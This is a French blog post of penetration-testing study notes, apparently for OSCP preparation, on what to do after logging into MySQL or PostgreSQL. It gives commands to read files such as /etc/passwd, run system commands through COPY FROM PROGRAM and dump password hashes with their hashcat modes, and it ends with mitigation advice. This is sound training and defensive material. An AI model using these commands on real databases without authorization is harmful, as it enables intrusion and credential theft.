---
lang: fr
title: "MySQL et PostgreSQL : après la connexion"
permalink: /posts/mysql-and-postgresql-after-the-login/
date: 2026-12-27 12:20:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, mysql, postgresql, database]
description: "Quel droit vérifier en premier, comment chaque base touche aux fichiers, et pourquoi une seule lance des commandes directement."
---

## Quand l'utiliser

Quand le port 3306 ou 5432 est ouvert et que vous avez un mot de passe, ou quand le fichier de configuration d'une application web vient de vous en donner un. La base n'écoute souvent qu'en local : passez par une [redirection de port](/posts/port-forwarding-with-ssh-chisel-and-socat/).

## Commandes rapides

```bash
mysql -h 10.10.10.10 -u root -p
psql -h 10.10.10.10 -U postgres
```

Dans MySQL, qui suis-je et où puis-je écrire ?

```sql
SELECT version(), current_user();
SHOW GRANTS;
SHOW VARIABLES LIKE 'secure_file_priv';
SELECT user, host, plugin FROM mysql.user;
```

Dans PostgreSQL, suis-je superutilisateur ?

```sql
SELECT version(), current_user;
SELECT rolname, rolsuper FROM pg_roles WHERE rolname = current_user;
SELECT pg_has_role(current_user, 'pg_execute_server_program', 'member');
```

## Comment ça marche

Commencez par les tables de l'application : comptes, hashs de mots de passe, clés d'API. La suite dépend d'un seul droit.

| | MySQL, MariaDB | PostgreSQL |
|---|---|---|
| Droit décisif | `FILE` | superutilisateur, ou `pg_execute_server_program` |
| Lire un fichier | `LOAD_FILE()` | `pg_read_file()` |
| Écrire un fichier | `INTO OUTFILE` | `COPY ... TO` |
| Lancer une commande | pas de voie directe | `COPY ... FROM PROGRAM` |
| Tourne sous | `mysql` | `postgres` |

### MySQL : les fichiers

```sql
SELECT LOAD_FILE('/var/www/html/config.php');
SELECT 'test' INTO OUTFILE '/var/lib/mysql-files/test.txt';
```

`secure_file_priv` décide de tout :

- un dossier : lecture et écriture s'y limitent ;
- vide : aucune limite, il ne reste que les droits du système ;
- `NULL` : les deux sont désactivées.

Pour lancer des commandes, il faut un détour : une page dans une racine web, ou une bibliothèque ajoutée au serveur (UDF). La seconde demande d'écrire dans le dossier des plugins, ce qui est rare sur une installation récente.

### PostgreSQL : fichiers et commandes

```sql
SELECT pg_read_file('/etc/passwd');
CREATE TEMP TABLE output (line text);
COPY output FROM PROGRAM 'id';
SELECT * FROM output;
```

`COPY ... FROM PROGRAM` est une fonction documentée, pas une vulnérabilité. PostgreSQL considère qu'un superutilisateur a déjà les droits du compte `postgres`.

### Les hashs

```sql
SELECT user, authentication_string FROM mysql.user;
SELECT usename, passwd FROM pg_shadow;
```

| Format | Hashcat |
|---|---|
| MySQL, `*` puis 40 caractères | 300 |
| MySQL 8, `$A$` | 7401 |
| PostgreSQL, `md5...` | 12 |
| PostgreSQL, `SCRAM-SHA-256` | 28600 |

## Erreurs fréquentes

- **`-p motdepasse` avec une espace dans `mysql`.** Le mot est pris pour un nom de base. Utilisez `-p` seul, et tapez-le.
- **Conclure d'un `Access denied`.** Les comptes MySQL dépendent de l'adresse d'origine : `root@localhost` refuse les connexions de l'extérieur.
- **`LOAD_FILE()` renvoie `NULL`.** Il ne dit pas pourquoi : fichier absent, droits du système ou `secure_file_priv`.
- **Vouloir écraser un fichier.** `INTO OUTFILE` refuse s'il existe déjà.
- **Laisser des tables derrière soi.** Une table temporaire disparaît à la déconnexion.

## Détection et atténuation

- Un compte par application, limité à sa propre base, sans `FILE` ni droits de superutilisateur.
- Garder `secure_file_priv` sur un dossier dédié.
- Ne pas exposer le port, et ne pas réutiliser le mot de passe de la base pour un compte système.
- Journaliser et alerter sur `COPY ... PROGRAM` et `INTO OUTFILE`, et sur un shell lancé par le processus de la base.

## Références

- [MySQL : secure_file_priv](https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html#sysvar_secure_file_priv)
- [PostgreSQL : COPY](https://www.postgresql.org/docs/current/sql-copy.html)
- [PostgreSQL : rôles prédéfinis](https://www.postgresql.org/docs/current/predefined-roles.html)
